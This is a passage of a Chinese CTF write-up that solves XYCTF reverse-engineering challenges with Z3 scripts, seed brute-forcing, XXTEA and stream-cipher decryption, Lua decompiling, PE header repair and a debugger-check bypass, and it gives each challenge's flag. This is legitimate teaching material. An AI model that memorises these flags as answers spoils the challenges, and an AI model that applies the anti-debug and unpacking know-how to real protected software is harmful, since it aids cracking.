[+] Found 59 files in CArchive
[+] Beginning extraction...please standby
[+] Possible entry point: pyiboot01_bootstrap.pyc
[+] Possible entry point: ezmath.pyc
[!] Warning: This script is running in a different Python version than the one used to build the executable.
[!] Please run this script in Python 3.8 to prevent extraction errors during unmarshalling
[!] Skipping pyz extraction
[+] Successfully extracted pyinstaller archive: C:\Users\Munchkin7035\Desktop\ezmath.exe

You can now use a python decompiler on the pyc files within the extracted directory
```

然后pycdc走一个：

![](./images/64.webp)

这稍微整理一下：

```python
(((((((((((((((((((((( flag[23] * flag[23] ) + ( flag[12] * flag[12] ) + ( flag[1] * flag[1] ) - ( flag[24] * 222 )) + ( flag[22] * flag[22] ) + ( flag[31] * flag[31] ) + ( flag[26] * flag[26] ) - ( flag[9] * 178 ) - ( flag[29] * 232 )) + ( flag[17] * flag[17] ) - ( flag[23] * 150 ) - ( flag[6] * 226 ) - ( flag[7] * 110 )) + ( flag[19] * flag[19] ) + ( flag[2] * flag[2] ) - ( flag[0] * 176 )) + ( flag[10] * flag[10] ) - ( flag[12] * 198 )) + ( flag[24] * flag[24] ) + ( flag[9] * flag[9] ) - ( flag[3] * 168 )) + ( flag[8] * flag[8] ) - ( flag[2] * 134 )) + ( flag[14] * flag[14] ) - ( flag[13] * 170 )) + ( flag[4] * flag[4] ) - ( flag[10] * 142 )) + ( flag[27] * flag[27] ) + ( flag[15] * flag[15] ) - ( flag[15] * 224 )) + ( flag[16] * flag[16] ) - ( flag[11] * 230 ) - ( flag[1] * 178 )) + ( flag[28] * flag[28] ) - ( flag[5] * 246 ) - ( flag[17] * 168 )) + ( flag[30] * flag[30] ) - ( flag[21] * 220 ) - ( flag[22] * 212 ) - ( flag[16] * 232 )) + ( flag[25] * flag[25] ) - ( flag[4] * 140 ) - ( flag[31] * 250 ) - ( flag[28] * 150 )) + ( flag[11] * flag[11] ) + ( flag[13] * flag[13] ) - ( flag[14] * 234 )) + ( flag[7] * flag[7] ) - ( flag[8] * 174 )) + ( flag[3] * flag[3] ) - ( flag[25] * 242 )) + ( flag[29] * flag[29] ) + ( flag[5] * flag[5] ) - ( flag[30] * 142 ) - ( flag[26] * 170 ) - ( flag[19] * 176 )) + ( flag[0] * flag[0] ) - ( flag[27] * 168 )) + ( flag[20] * flag[20] ) - ( flag[20] * 212 )) + ( flag[21] * flag[21] ) + ( flag[6] * flag[6] ) + ( flag[18] * flag[18] ) - ( flag[18] * 178 )) + 297412 == 0
```

~~额 这要是跑Z3 那必是跑不通的 至于为啥 因为我跑了半天跑不通~~

呃啊啊啊 经过高人指点 这题Z3能跑通 但是要用Real类型而不是Int类型

但是观察到每一个flag[i]都有`(flag[i]*flag[i])-(flag[i]*num)`那就稍微先整理一下num吧

经过一顿手动整理：

```python
diff = [176,178,134,168,140,246,226,110,174,178,142,230,198,170,234,224,232,168,178,176,212,220,212,150,222,242,170,168,150,232,142,250]
```

呃 这是不是有点眼熟，尤其是这个176,178就好像那个XY

然后我除了个2，就出来了flag

flag：XYCTF{q7WYGscUuptTYXjnjKoyUTKtG}

### 5.10. ez_enc

这样的妹妹给我来一沓

发现手算没算明白 就直接用z3秒了

```python
from z3 import *

inp = [BitVec(f'inp_{i}',8) for i in range(34)]

key = [ord(i) for i in "IMouto"]
for i in range(len(inp)-1):
    inp[i]= key[i%6]^(inp[i+1]+(inp[i]%20))

ans = [0x27,0x24,0x17,0x0B,0x50,0x03,0xC8,0x0C,0x1F,0x17,0x36,0x55,0xCB,0x2D,0xE9,0x32,0x0E,0x11,0x26,0x02,0x0C,0x07,0xFC,0x27,0x3D,0x2D,0xED,0x35,0x59,0xEB,0x3C,0x3E,0xE4,0x7D]

s = Solver()
for i in range(len(inp)):
    s.add(ans[i]==inp[i])

print(s.check())
ans = s.model()
ans = dict(zip([str(i) for i in ans],[ans[i] for i in ans]))
for i in range(34):
    print(chr(ans[f"inp_{i}"].as_long()),end="")
```

### 5.11. ez_rand

srand竟然用的int16这不爆破？

![](./images/65.webp)

```c++
#include<stdio.h>
#include<string.h>
#include<stdlib.h>
const unsigned char enc[] = {0x5D,0x0C,0x6C,0xEA,0x46,0x19,0xFC,0x34,0xB2,0x62,0x23,0x07,0x62,0x22,0x6E,0xFB,0xB4,0xE8,0xF2,0xA9,0x91,0x12,0x21,0x86,0xDB,0x8E,0xE9,0x43,0x4D};
int main(){
	char ans[0x100]={0};
	for(int i=0;i<=0xFFFF;i++){
		srand(i);
		for(int i=0;i<29;i++){
			ans[i] = enc[i]^(rand()%0xFF);
		}
		if(strncmp(ans,"XYCTF",5)==0)break;
		if(strncmp(ans,"xyctf",5)==0)break;
		if(strncmp(ans,"flag",4)==0)break;
	}
	printf(ans);
	return 0;
}
```

得出flag：XYCTF{R@nd_1s_S0_S0_S0_easy!}

### 5.12. 何须相思煮余年

cyberchif from hex转成二进制 然后32bit拖进ida：

![](./images/66.webp)

这就简单了，直接python交互解决(可恶 我当初为啥不保存个脚本)：

```python
>>> enc = [88,88,134,87,74,118,318,101,59,92,480,60,65,41,770,110,73,31,918,39,120,27,1188,47,77,24,1352,44,81,23,1680,46,85,15,1870,66,91,16,4750]
>>> _0 = lambda i,j:i-j
>>> _1 = lambda i,j:i+j
>>> _2 = lambda i,j:i//j
>>> _3 = lambda i,j:i^j
>>> arr = [_0,_1,_2,_3]
>>> _ = [arr[i%4](enc[i],i) for i in range(len(enc))]
>>> _
[88, 89, 67, 84, 70, 123, 53, 98, 51, 101, 48, 55, 53, 54, 55, 97, 57, 48, 51, 52, 100, 48, 54, 56, 53, 49, 52, 55, 53, 52, 56, 49, 53, 48, 55, 97, 55, 53, 125]
>>> _ = [chr(i) for i in _]
>>> _
['X', 'Y', 'C', 'T', 'F', '{', '5', 'b', '3', 'e', '0', '7', '5', '6', '7', 'a', '9', '0', '3', '4', 'd', '0', '6', '8', '5', '1', '4', '7', '5', '4', '8', '1', '5', '0', '7', 'a', '7', '5', '}']
>>> "".join(_)
'XYCTF{5b3e07567a9034d06851475481507a75}'
```

### 5.13. 砸核桃

有壳 脱壳

![](./images/67.webp)

![](./images/68.webp)

ida反编译结果是简单异或

![](./images/69.webp)

![](./images/70.webp)

### 5.14. What’s this

拖进DIE里竟然告诉我是lua 那就去查lua咋逆向好了

`java -jar C:\Users\Munchkin7035\Desktop\unluac_2023_12_24.jar "C:\Users\Munchkin7035\Desktop\what's this (1)" >> out.txt`

```lua
require("base64")
obfuscated_output = to_base64(output)
obfuscated_output = string.reverse(obfuscated_output)
obfuscated_output = string.gsub(obfuscated_output, "g", "3")
obfuscated_output = string.gsub(obfuscated_output, "H", "4")
obfuscated_output = string.gsub(obfuscated_output, "W", "6")
invalid_variable = obfuscated_output:rep(5)
if obfuscated_output == "==AeuFEcwxGPuJ0PBNzbC16ctFnPB5DPzI0bwx6bu9GQ2F1XOR1U" then
  print("You get the flag.")
else
  print("F**k!")
end
```

output -> b64 -> 字符串替换 -> reverse -> enc

在往上找到output的赋值操作

```lua
for i = 1, string.len(flag) do
  temp = string.byte(value, i)
  temp = string.char(temp + 3)
  output = output .. temp
end
```

value -> +3 -> output

再往上找value赋值

```lua
while true do
  local temp = string.byte(flag, i)
  temp = string.char(Xor(temp, 8) % 256)
  value = value .. temp
  i = i + 1
  if i > string.len(flag) then
    break
  end
end
```

flag -> xor 8 -> value

然后通过cyberchif得出flag：

```
https://gchq.github.io/CyberChef/#recipe=Reverse('Character')Find_/_Replace(%7B'option':'Simple%20string','string':'3'%7D,'g',true,false,true,false)Find_/_Replace(%7B'option':'Simple%20string','string':'4'%7D,'H',true,false,true,false)Find_/_Replace(%7B'option':'Simple%20string','string':'6'%7D,'W',true,false,true,false)From_Base64('A-Za-z0-9%2B/%3D',true,false)SUB(%7B'option':'Hex','string':'3'%7D)XOR(%7B'option':'Hex','string':'8'%7D,'Standard',false)&input=PT1BZXVGRWN3eEdQdUowUEJOemJDMTZjdEZuUEI1RFB6STBid3g2YnU5R1EyRjFYT1IxVQ&ieol=CRLF&oeol=CR
```

![](./images/71.webp)

### 5.15. Findme

![](./images/72.webp)

生成的密码表，咋生成的我实在不想管了，就直接抄了一遍代码

然后是配合random来插值，只要重新跑一跑代码来跳过就行

```c++
#include<stdio.h>
#include<string.h>
#include<stdint.h>
#include<stdlib.h>
#include<assert.h>
uint8_t byte_14001D960[512];
const char* Str = "Find_Doraemon";
uint8_t byte_14001D201;
void init(){
  char v9[532];
  int j;
  int v7 = strlen(Str);
  int v11 = 0;
  int v12 = 0;
  memset(v9, 0, 0x200);
  for ( j = 0; j < 0x200; ++j )
  {
    byte_14001D960[j] = -(char)j;
    v9[j] = Str[j % v7];
  }
  while ( v11 < 512 )
  {
    v12 = ((unsigned __int8)v9[v11] + byte_14001D960[v11] + v12) % 512;
    byte_14001D201 = byte_14001D960[v11];
    byte_14001D960[v11] = byte_14001D960[v12];
    byte_14001D960[v12] = byte_14001D201;
    ++v11;
  }
}

int main(){
	int v13=0,v14=0,v11=0,v12,i,v8;
	uint8_t v15,v16;
	init();
	for(int i=0;i<512;i++){
		if(i%16==0)printf("\n");
		printf("%02X ",byte_14001D960[i]);
	}
	FILE* fin=fopen(R"(C:\Users\jht3\Downloads\Findme\Doraemon1)","rb");
	FILE* fout=fopen(R"(C:\Users\jht3\Downloads\Findme\Doraemon3)","wb");
	while(!feof(fin)){
		v13 = (v13 + 1) % 512;
		v14 = (byte_14001D960[v13] + v14) % 512;
		byte_14001D201 = byte_14001D960[v13];
		byte_14001D960[v13] = byte_14001D960[v14];
		byte_14001D960[v14] = byte_14001D201;
		v16 = byte_14001D960[(unsigned __int8)((byte_14001D960[v14] + byte_14001D960[v13]) % 512)];
		v15 = v16 ^ fgetc(fin);
      	fputc(v15, fout);
      	srand(byte_14001D960[v11 % 512]);
		v12 = rand() % 4;
		//printf("v12 %d\n",v12);
		for ( i = 0; i < v12; ++i )
		{
			v8 = rand();
			if(!feof(fin))assert(v8 % 0x100==fgetc(fin));
			else break;
		}
		++v11;
	}
	fclose(fin);
	fclose(fout);
	return 0;
}
```

然后就能获得Dorameon3，查看一下代码

![](./images/73.webp)

额，读入xor key，然后还不知道输出文件格式，一时间没什么思路，但是还剩可以先做一下xor14的

![](./images/74.webp)

看到有Doraemon的字符循环，猜测把原文件的空白字节段给xor了的结果，于是猜测xor key就是Doraemon：

![](./images/75.webp)

cyberchif还贴心的识别出了这是个gif，真不错，打开看见flag

![](./images/76.webp)

### 5.16. ez_cube

你会玩魔方吗，反正我不会

![](./images/77.png)

观察到长度只有12，操作还只有4种，那就 爆破 由于要最简操作还能做个剪枝 跑的应该挺快(大概)！

```python
import itertools
import subprocess
import time

# 四个字符
chars = ["R", "U", "r", "u"]
length = 12

# 利用itertools.product生成所有可能的排列组合
permutations = itertools.product(chars, repeat=length)

# 筛选出长度为12的字符串
result = ["".join(p) for p in permutations if len(p) == length]

result = [
    i
    for i in result
    if not any([k in i for k in ["Rr", "rR", "Uu", "uU", "RRR", "rrr", "UUU", "uuu"]])
]

def check(ans):
    RedFace = ["Red"] * 9
    BlueFace = ["Blue"] * 9
    GreenFace = ["Green"] * 9
    OrangeFace = ["Orange"] * 9
    YellowFace = ["Yellow"] * 9
    WhiteFace = ["White"] * 9

    BlueFace[1] = "Red"
    RedFace[1] = "Green"
    GreenFace[1] = "Blue"

    def R():
        v1 = RedFace[2]
        v2 = RedFace[5]
        v3 = RedFace[8]
        RedFace[2] = WhiteFace[2]
        RedFace[5] = WhiteFace[5]
        RedFace[8] = WhiteFace[8]
        WhiteFace[2] = OrangeFace[6]
        WhiteFace[5] = OrangeFace[3]
        WhiteFace[8] = OrangeFace[0]
        OrangeFace[0] = YellowFace[8]
        OrangeFace[3] = YellowFace[5]
        OrangeFace[6] = YellowFace[2]
        YellowFace[2] = v1
        YellowFace[5] = v2
        YellowFace[8] = v3
        v4 = GreenFace[1]
        GreenFace[1] = GreenFace[3]
        GreenFace[3] = GreenFace[7]
        GreenFace[7] = GreenFace[5]
        GreenFace[5] = v4
        v5 = GreenFace[0]
        GreenFace[0] = GreenFace[6]
        GreenFace[6] = GreenFace[8]
        GreenFace[8] = GreenFace[2]
        GreenFace[2] = v5

    def U():
        v1 = RedFace[0]
        v2 = RedFace[1]
        v3 = RedFace[2]
        RedFace[0] = GreenFace[0]
        RedFace[1] = GreenFace[1]
        RedFace[2] = GreenFace[2]
        GreenFace[0] = OrangeFace[0]
        GreenFace[1] = OrangeFace[1]
        GreenFace[2] = OrangeFace[2]
        OrangeFace[0] = BlueFace[0]
        OrangeFace[1] = BlueFace[1]
        OrangeFace[2] = BlueFace[2]
        BlueFace[0] = v1
        BlueFace[1] = v2
        BlueFace[2] = v3
        v4 = YellowFace[1]
        YellowFace[1] = YellowFace[3]
        YellowFace[3] = YellowFace[7]
        YellowFace[7] = YellowFace[5]
        YellowFace[5] = v4
        v5 = YellowFace[0]
        YellowFace[0] = YellowFace[6]
        YellowFace[6] = YellowFace[8]
        YellowFace[8] = YellowFace[2]
        YellowFace[2] = v5

    def r():
        v1 = RedFace[2]
        v2 = RedFace[5]
        v3 = RedFace[8]
        RedFace[2] = YellowFace[2]
        RedFace[5] = YellowFace[5]
        RedFace[8] = YellowFace[8]
        YellowFace[2] = OrangeFace[6]
        YellowFace[5] = OrangeFace[3]
        YellowFace[8] = OrangeFace[0]
        OrangeFace[0] = WhiteFace[8]
        OrangeFace[3] = WhiteFace[5]
        OrangeFace[6] = WhiteFace[2]
        WhiteFace[2] = v1
        WhiteFace[5] = v2
        WhiteFace[8] = v3
        v4 = GreenFace[1]
        GreenFace[1] = GreenFace[5]
        GreenFace[5] = GreenFace[7]
        GreenFace[7] = GreenFace[3]
        GreenFace[3] = v4
        v5 = GreenFace[0]
        GreenFace[0] = GreenFace[2]
        GreenFace[2] = GreenFace[8]
        GreenFace[8] = GreenFace[6]
        GreenFace[6] = v5

    def u():
        v1 = RedFace[0]
        v2 = RedFace[1]
        v3 = RedFace[2]
        RedFace[0] = BlueFace[0]
        RedFace[1] = BlueFace[1]
        RedFace[2] = BlueFace[2]
        BlueFace[0] = OrangeFace[0]
        BlueFace[1] = OrangeFace[1]
        BlueFace[2] = OrangeFace[2]
        OrangeFace[0] = GreenFace[0]
        OrangeFace[1] = GreenFace[1]
        OrangeFace[2] = GreenFace[2]
        GreenFace[0] = v1
        GreenFace[1] = v2
        GreenFace[2] = v3
        v4 = YellowFace[1]
        YellowFace[1] = YellowFace[5]
        YellowFace[5] = YellowFace[7]
        YellowFace[7] = YellowFace[3]
        YellowFace[3] = v4
        v5 = YellowFace[0]
        YellowFace[0] = YellowFace[2]
        YellowFace[2] = YellowFace[8]
        YellowFace[8] = YellowFace[6]
        YellowFace[6] = v5

    d = {"R": R, "U": U, "r": r, "u": u}
    for i in ans:
        d[i]()
    if all(
        [
            all([i == "Red" for i in RedFace]),
            all([i == "Blue" for i in BlueFace]),
            all([i == "Green" for i in GreenFace]),
            all([i == "Orange" for i in OrangeFace]),
            all([i == "Yellow" for i in YellowFace]),
            all([i == "White" for i in WhiteFace]),
        ]
    ):
        print(ans)

for res in result:
    res = ''.join(res)
    if any([i in res for i in ["Rr","rR","Uu","uU","RRR","rrr","UUU","uuu"]]):
        continue
    check(res)
```

得出flag：

```
RuRURURuruRR
RuRURURururr
```

### 5.17. easy language

易语言啊 装个易语言插件，可以补全很多函数

![](./images/78.webp)

但是我没装中文函数补丁 就只能看j______的函数名了，总之至少看到了AES-ECB加密

![](./images/79.webp)

↑字符集比较

绕过debuger检测：

![](./images/80.webp)

在这里改变RIP就行

找出密文

![](./images/81.webp)

在比较函数附近内存能看到这个b64的字符串

![](./images/82.webp)

在aes加密函数附近能找到这个key，动调也能发现IV得0，然后得到flag

![](./images/83.webp)

### 5.18. 给阿姨倒一杯卡布奇诺

魔改xxtea，多了个sum+i

![](./images/84.webp)

```c++
#include<stdio.h>
#include<stdint.h>

uint32_t data1=0x5F797274,data2=0x64726168;

void encrypt(uint32_t *v, uint32_t *k)
{
  int i; // [rsp+20h] [rbp-10h]
  uint32_t sum; // [rsp+24h] [rbp-Ch]
  uint32_t v1a; // [rsp+28h] [rbp-8h]
  uint32_t v1; // [rsp+28h] [rbp-8h]
  uint32_t v0; // [rsp+2Ch] [rbp-4h]

  sum = 1853174124*0x20;
  v0 = v[0];
  v1 = v[1];
  for ( i = 0x1F; i >=0; i-- )
  {
    v1 -= ((v0 >> 5) + k[3]) ^ (v0 + sum) ^ (k[2] + 16 * v0) ^ (sum + i);
    v0 -= ((v1 >> 5) + k[1]) ^ (v1 + sum) ^ (*k + 16 * v1) ^ (sum + i);
    sum -= 1853174124;
  }
  v0 ^= data1;
  v1 ^= data2;
  data1 = v[0];
  data2 = v[1];
  v[0] = v0;
  v[1] = v1;
}
int main(){
  uint32_t key[4]; // [rsp+60h] [rbp-40h] BYREF
  uint32_t array[8]; // [rsp+70h] [rbp-30h]
  array[0] = 0x9B28ED45;
  array[1] = 0x145EC6E9;
  array[2] = 0x5B27A6C3;
  array[3] = 0xE59E75D5;
  array[4] = 0xE82C2500;
  array[5] = 0xA4211D92;
  array[6] = 0xCD8A4B62;
  array[7] = 0xA668F440;
  key[0] = 0x65766967;
  key[1] = 0x756F795F;
  key[2] = 0x7075635F;
  key[3] = 0x6165745F;
	encrypt(array,key);
	encrypt(&array[2],key);
	encrypt(&array[4],key);
	encrypt(&array[6],key);
	printf("%X %X ",array[0],array[1]);
	printf("%X %X ",array[2],array[3]);
	printf("%X %X ",array[4],array[5]);
	printf("%X %X \n",array[6],array[7]);
	printf("%32s",array);
	return 0;
}
```

flag:flag{133bffe401d223a02385d90c5f1ca377}

### 5.19. 馒头

手搓哈夫曼树是吧

![](./images/85.webp)

然后就，根据字符顺序挨个把权重转化成字符即可

flag：XYCTF{xaf1svut7rojh3de0}

### 5.20. 舔狗四部曲–简爱

![](./images/86.png)

这里howtolove是个虚拟机，而src是flag{Love_is_not_one_sided_Love}，虽然我上面的tea算法好像是个fake_flag，我没太注意就没管

总之就是输入走howtolove然后和src比较，相等就行了，至于这个虚拟机怎么相等，就交给z3罢

```python
from z3 import *

v2 = [0]*1500
v2[32] = 2
v2[65] = 2
v2[66] = 4
v2[98] = 2
v2[99] = 5
v2[185] = 2
v2[186] = 2
v2[187] = 1
v2[188] = 1
v2[189] = 1
v2[190] = 1
v2[191] = 1
v2[192] = 1
v2[193] = 1
v2[194] = 1
v2[195] = 1
v2[196] = 1
v2[197] = 1
v2[198] = 1
v2[199] = 1
v2[200] = 1
v2[201] = 1
v2[202] = 1
v2[203] = 1
v2[204] = 1
v2[205] = 1
v2[206] = 1
v2[207] = 1
v2[208] = 1
v2[209] = 1
v2[210] = 1
v2[211] = 1
v2[212] = 1
v2[213] = 1
v2[214] = 1
v2[215] = 1
v2[216] = 1
v2[217] = 1
v2[218] = 1
v2[219] = 1
v2[220] = 1
v2[221] = 1
v2[222] = 1
v2[223] = 1
v2[224] = 1
v2[225] = 1
v2[226] = 1
v2[227] = 1
v2[228] = 1
v2[229] = 2
v2[232] = 2
v2[256] = 2
v2[257] = 5
v2[303] = 1
v2[304] = 1
v2[305] = 1
v2[306] = 1
v2[307] = 2
v2[308] = 5
v2[328] = 1
v2[329] = 1
v2[330] = 1
v2[331] = 1
v2[332] = 1
v2[333] = 1
v2[334] = 1
v2[335] = 1
v2[336] = 1
v2[337] = 1
v2[338] = 1
v2[339] = 1
v2[340] = 1
v2[341] = 1
v2[342] = 2
v2[353] = 2
v2[354] = 5
v2[430] = 2
v2[431] = 2
v2[432] = 5
v2[523] = 2
v2[524] = 5
v2[564] = 2
v2[565] = 5
v2[627] = 2
v2[628] = 1
v2[629] = 1
v2[630] = 1
v2[631] = 1
v2[632] = 1
v2[633] = 1
v2[634] = 1
v2[635] = 1
v2[636] = 1
v2[637] = 1
v2[638] = 1
v2[639] = 1
v2[640] = 1
v2[641] = 1
v2[642] = 1
v2[643] = 1
v2[644] = 1
v2[645] = 1
v2[646] = 1
v2[647] = 2
v2[648] = 4
v2[649] = 1
v2[650] = 1
v2[651] = 1
v2[652] = 1
v2[653] = 2
v2[680] = 2
v2[687] = 2
v2[688] = 4
v2[698] = 2
v2[766] = 2
v2[767] = 5
v2[818] = 2
v2[819] = 1
v2[820] = 2
v2[827] = 2
v2[828] = 5
v2[846] = 2
v2[847] = 5
v2[890] = 2
v2[891] = 1
v2[892] = 1
v2[893] = 1
v2[894] = 1
v2[895] = 1
v2[896] = 1
v2[897] = 1
v2[898] = 1
v2[899] = 1
v2[900] = 1
v2[901] = 1
v2[902] = 1
v2[903] = 1
v2[904] = 1
v2[905] = 1
v2[906] = 1
v2[907] = 1
v2[908] = 1
v2[909] = 1
v2[910] = 1
v2[911] = 1
v2[912] = 1
v2[913] = 1
v2[914] = 1
v2[915] = 1
v2[916] = 1
v2[917] = 1
v2[918] = 1
v2[919] = 1
v2[920] = 1
v2[921] = 1
v2[922] = 1
v2[923] = 1
v2[924] = 1
v2[925] = 1
v2[926] = 1
v2[927] = 1
v2[928] = 1
v2[929] = 1
v2[930] = 1
v2[931] = 1
v2[932] = 1
v2[933] = 2
v2[934] = 5
v2[989] = 2
v2[994] = 2
v2[995] = 1
v2[996] = 1
v2[997] = 1
v2[998] = 1
v2[999] = 1
v2[1000] = 1
v2[1001] = 1
v2[1002] = 1
v2[1003] = 1
v2[1013] = 1
v2[1014] = 1
v2[1015] = 1
v2[1016] = 1
v2[1017] = 1
v2[1018] = 1
v2[1019] = 1
v2[1020] = 1
v2[1021] = 1
v2[1022] = 1
v2[1023] = 1
v2[1024] = 1
v2[1025] = 1
v2[1026] = 1
v2[1027] = 2
v2[1028] = 3

inp = [BitVec(f"char_{i}",8) for i in range(32)]
a1 = inp[:]
v4 = 0

for i in v2:
    if i==0:
        a1[v4] += 1
    elif i==1:
        a1[v4] -= 1
    elif i==2:
        v4 += 1
    elif i==3:
        break
    elif i==4:
        a1[v4]=a1[v4]+a1[v4+1]-70
    elif i==5:
        a1[v4]=a1[v4]-a1[v4+1]+70

flag = "flag{Love_is_not_one_sided_Love}"

s = Solver()
for i in range(32):
    s.add(a1[i]==ord(flag[i]))

s.check()
ans = s.model()
for i in inp:
    print(chr(ans[i].as_long()),end="")
```

### 5.21. 舔狗四部曲–相逢已是上上签

拖进DIE里 看DIE信息以为又nm来一道16位汇编题，但是IDA 16bit模式打不开，HxD打开一看"This program cannot be run in DOS mode"，这不是我们亲爱的DOS头吗，那这题绝对不是16位汇编了啊，那八成是魔改DOS头了，那问题来了，为啥DIE读出来DOS头了没读出来PE头呢，010 启动！

![](./images/87.webp)

合着PE头偏移给改了啊，那我改回去不就好了，把这个值改成100h然后拖进die：

![](./images/88.webp)

是32位程序呢，拖进DIA里：

先是读进一个key，然后是一大坨比较，然后读入flag，通过key xxtea，最后和v6比较

![](./images/89.webp)

先解决key的问题，用z3把他秒了：

```python
from z3 import *

byte_422918 = [Int(f"char_{i}") for i in range(6)]

s = Solver()
s.add(
    532 * byte_422918[5]
    + 829 * byte_422918[4]
    + 258 * byte_422918[3]
    + 811 * byte_422918[2]
    + 997 * byte_422918[1]
    + 593 * byte_422918[0]
    == 292512
)
s.add(
    576 * byte_422918[5]
    + 695 * byte_422918[4]
    + 602 * byte_422918[3]
    + 328 * byte_422918[2]
    + 686 * byte_422918[1]
    + 605 * byte_422918[0]
    == 254496
)
s.add(
    580 * byte_422918[5]
    + 448 * byte_422918[4]
    + 756 * byte_422918[3]
    + 449 * byte_422918[2]
    + (byte_422918[1] *(1 << 9))
    + 373 * byte_422918[0]
    == 222479
)
s.add(
    597 * byte_422918[5]
    + 855 * byte_422918[4]
    + 971 * byte_422918[3]
    + 422 * byte_422918[2]
    + 635 * byte_422918[1]
    + 560 * byte_422918[0]
    == 295184
)
s.add(
    524 * byte_422918[5]
    + 324 * byte_422918[4]
    + 925 * byte_422918[3]
    + 388 * byte_422918[2]
    + 507 * byte_422918[1]
    + 717 * byte_422918[0]
    == 251887
)
s.add(
    414 * byte_422918[5]
     + 495 * byte_422918[4]
     + 518 * byte_422918[3]
     + 884 * byte_422918[2]
     + 368 * byte_422918[1]
     + 312 * byte_422918[0] == 211260
)
for i in byte_422918:
    s.add(i>=0)
    s.add(i<=0xFF)

s.check()
print(s.model())
```

```
[char_1 = 89,
 char_5 = 33,
 char_4 = 70,
 char_0 = 88,
 char_2 = 67,
 char_3 = 84]
```

整理一下，key就是`XYCTF!`，那flag也好说了，xxtea只要逆着算就能还原：

```c++
#include<stdio.h>
#include<stdint.h>
const char* key = "XYCTF!";
void enc(uint32_t *enc){
    uint32_t sum = 0;
    for(int i=0;i<12;i++)
    {
		sum -= 0x61C88647;
		uint32_t v6 = (sum >> 2) & 5;
		for (int j=0;j<8;++j)
		{
			uint32_t next = enc[(j+1)%8];
			uint32_t last = enc[(j-1+8)%8];
			enc[j] +=((last^key[v6^j&5])+(next^sum))^(((16*last)^(next>>3))+((4*next)^(last>>5)));
		}
    }
}
void re(uint32_t *enc){
	uint32_t sum = -0x61C88647*12;
	for(int i=0;i<12;i++){
      	uint32_t v6 = (sum >> 2) & 5;
		for(int j=7;j>=0;j--){
			uint32_t next = enc[(j+1)%8];
			uint32_t last = enc[(j-1+8)%8];
			enc[j] -=((last^key[v6^j&5])+(next^sum))^(((16*last)^(next>>3))+((4*next)^(last>>5)));
		}
      	sum += 0x61C88647;
	}
}
int main(){
	uint32_t arr[] = {0x66697271,0x896E2285,0xC5188C1B,0x72BCFD03,0x538011CA,0x4DA146AC,0x86630D6B,0xF89797F0};
	re(arr);
	for(int i=0;i<8;i++){
		printf("%X ",arr[i]);
	}
	printf("\n%s",arr);
	return 0;
}
```

flag：XYCTF{XXTEA_AND_Z3_1s_S0_easy!!}

### 5.22. 舔狗四部曲–记忆的时光机

好像有点花指令啊，拖进去main张这样：

![](./images/90.webp)

看一眼汇编，呃

![](./images/91.webp)

很显然ida没看出来这个jmp rax是啥，而且看样子好像是在main的栈上弄了个地址数组挨个jmp，那我，动调，启动！

把一路的汇编都复制下来，然后整理就行了

main函数：

```
.text:00006421AC80E0C0 endbr64
.text:00006421AC80E0C4 push    r15
.text:00006421AC80E0C6 lea     rdx, sub_6421AC80E220
.text:00006421AC80E0CD lea     rcx, sub_6421AC80E200
.text:00006421AC80E0D4 push    r14
.text:00006421AC80E0D6 lea     rsi, sub_6421AC80E1C0
.text:00006421AC80E0DD mov     r14d, 2
.text:00006421AC80E0E3 lea     r15, unk_6421AC80F310
.text:00006421AC80E0EA push    r13
.text:00006421AC80E0EC lea     r13, a99s                       ; "%99s"
.text:00006421AC80E0F3 push    r12
.text:00006421AC80E0F5 lea     r12, unk_6421AC80F118
.text:00006421AC80E0FC push    rbp
.text:00006421AC80E0FD push    rbx
.text:00006421AC80E0FE lea     ebx, [r14-1]
.text:00006421AC80E102 sub     rsp, 0B8h
.text:00006421AC80E109 mov     rax, fs:28h
.text:00006421AC80E112 mov     [rsp+0E8h+var_40], rax
.text:00006421AC80E11A lea     rax, sub_6421AC80E160
.text:00006421AC80E121 mov     [rsp+0E8h+var_E0], rdx
.text:00006421AC80E126 lea     rdx, sub_6421AC80E1E0
.text:00006421AC80E12D mov     [rsp+0E8h+var_D8], rcx
.text:00006421AC80E132 lea     rcx, sub_6421AC80E240
.text:00006421AC80E139 mov     [rsp+0E8h+var_D0], rdx
.text:00006421AC80E13E lea     rdx, sub_6421AC80E190
.text:00006421AC80E145 mov     [rsp+0E8h+var_C8], rcx
.text:00006421AC80E14A mov     [rsp+0E8h+var_C0], rsi
.text:00006421AC80E14F mov     [rsp+0E8h+var_B8], rdx
.text:00006421AC80E154 mov     [rsp+0E8h+var_E8], rax
.text:00006421AC80E158 jmp     rax
.text:00006421AC80E160 endbr64
.text:00006421AC80E164 lea     rsi, [rsp+arg_38]
.text:00006421AC80E169 mov     ecx, 0Ch
.text:00006421AC80E16E xor     eax, eax
.text:00006421AC80E170 mov     rdi, rsi
.text:00006421AC80E173 rep stosq
.text:00006421AC80E176 mov     dword ptr [rdi], 0
.text:00006421AC80E17C mov     rax, [rsp+rbx*8+0]
.text:00006421AC80E180 add     r14d, 1
.text:00006421AC80E184 lea     ebx, [r14-1]
.text:00006421AC80E188 jmp     rax
.text:00006421AC80E220 endbr64
.text:00006421AC80E224 lea     rdi, byte_6421AC80F008          ; s
.text:00006421AC80E22B add     r14d, 1
.text:00006421AC80E22F call    _puts
.text:00006421AC80E22F
.text:00006421AC80E234 mov     rax, [rsp+rbx*8+0]
.text:00006421AC80E238 lea     ebx, [r14-1]
.text:00006421AC80E23C jmp     rax
.text:00006421AC80E200 endbr64
.text:00006421AC80E204 mov     rdi, r12                        ; s
.text:00006421AC80E207 add     r14d, 1
.text:00006421AC80E20B call    _puts
.text:00006421AC80E20B
.text:00006421AC80E210 mov     rax, [rsp+rbx*8+0]
.text:00006421AC80E214 lea     ebx, [r14-1]
.text:00006421AC80E218 jmp     rax
.text:00006421AC80E1E0 endbr64
.text:00006421AC80E1E4 xor     eax, eax
.text:00006421AC80E1E6 lea     rsi, [rsp+arg_38]
.text:00006421AC80E1EB mov     rdi, r13
.text:00006421AC80E1EE call    ___isoc99_scanf
.text:00006421AC80E1EE
.text:00006421AC80E1F3 cmp     eax, 1
.text:00006421AC80E1F6 jz      short loc_6421AC80E17C
.text:00006421AC80E1F6
.text:00006421AC80E17C mov     rax, [rsp+rbx*8+0]
.text:00006421AC80E180 add     r14d, 1
.text:00006421AC80E184 lea     ebx, [r14-1]
.text:00006421AC80E188 jmp     rax
.text:00006421AC80E240 endbr64
.text:00006421AC80E244 lea     rdi, [rsp+arg_38]
.text:00006421AC80E249 add     r14d, 1
.text:00006421AC80E24D call    check
.text:00006421AC80E24D
.text:00006421AC80E252 mov     ebp, eax
